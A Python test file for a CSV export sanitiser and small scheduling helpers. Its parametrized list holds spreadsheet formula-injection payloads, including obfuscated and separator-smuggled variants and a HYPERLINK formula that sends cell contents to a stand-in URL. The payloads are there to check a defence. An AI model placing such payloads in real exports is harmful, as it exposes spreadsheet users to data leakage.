"""Small parts of the desk that need no database."""

import csv
import io
import uuid
from dataclasses import replace
from datetime import UTC, date, datetime, timedelta, timezone

import pytest

from secondknock.api.desk_store import Cursor
from secondknock.clock import IST
from secondknock.metrics.export import safe_cell
from secondknock.metrics.period import Period


def test_a_cursor_comes_back_exactly() -> None:
    cursor = Cursor(datetime(2026, 12, 21, 4, 30, 0, 123456, tzinfo=UTC), uuid.uuid4())
    assert Cursor.decode(cursor.encode()) == cursor
    # Another offset is the same moment.
    india = Cursor(cursor.updated_at.astimezone(timezone(timedelta(hours=5.5))), cursor.ref)
    assert Cursor.decode(india.encode()) == cursor
    # Whether it stands with those who need a person.
    waiting = replace(cursor, needs_human=True)
    assert Cursor.decode(waiting.encode()) == waiting != cursor


def test_a_period_is_whole_indian_days() -> None:
    period = Period(date(2026, 12, 21), date(2026, 12, 22))
    assert period.start == datetime(2026, 12, 21, tzinfo=IST)
    assert period.end == datetime(2026, 12, 23, tzinfo=IST)


@pytest.mark.parametrize(
    "formula",
    [
        "=1+1",
        "+1",
        "-1",
        "@SUM(A1)",
        " =1+1",
        "\t=1+1",
        "\r\n=1+1",
        "\u200b=1+1",
        "\ufeff=1+1",
        "\u00a0=1+1",
        "＝1+1",
        "＠SUM(A1)",
        "'=1+1",
        '"=1+1',
        "Flat 1;=1+1",
        "Flat 1|=1+1",
        'Flat 1","=1+1',
        "Flat 1\n=1+1",
        '=HYPERLINK("https://example.com/?a="&A1,"Click")',
    ],
)
def test_no_cell_starts_a_formula(formula: str) -> None:
    file = io.StringIO()
    csv.writer(file, quoting=csv.QUOTE_ALL).writerow([safe_cell(formula)])
    # As read by a sheet with commas, and by one that splits at semicolons or bars as well.
    for separator in ",;|\t":
        for cell in next(csv.reader(io.StringIO(file.getvalue()), delimiter=separator)):
            assert not cell.strip(' "').startswith(tuple("=+-@＝＋－＠\t\r\n")), cell


@pytest.mark.parametrize("text", ["Flat 12, MG Road", "2026-12-22", "a-b", "x=1", "कल शाम", ""])
def test_an_ordinary_cell_is_not_changed(text: str) -> None:
    assert safe_cell(text) == text


def test_nothing_gives_an_empty_cell() -> None:
    assert safe_cell(None) == ""
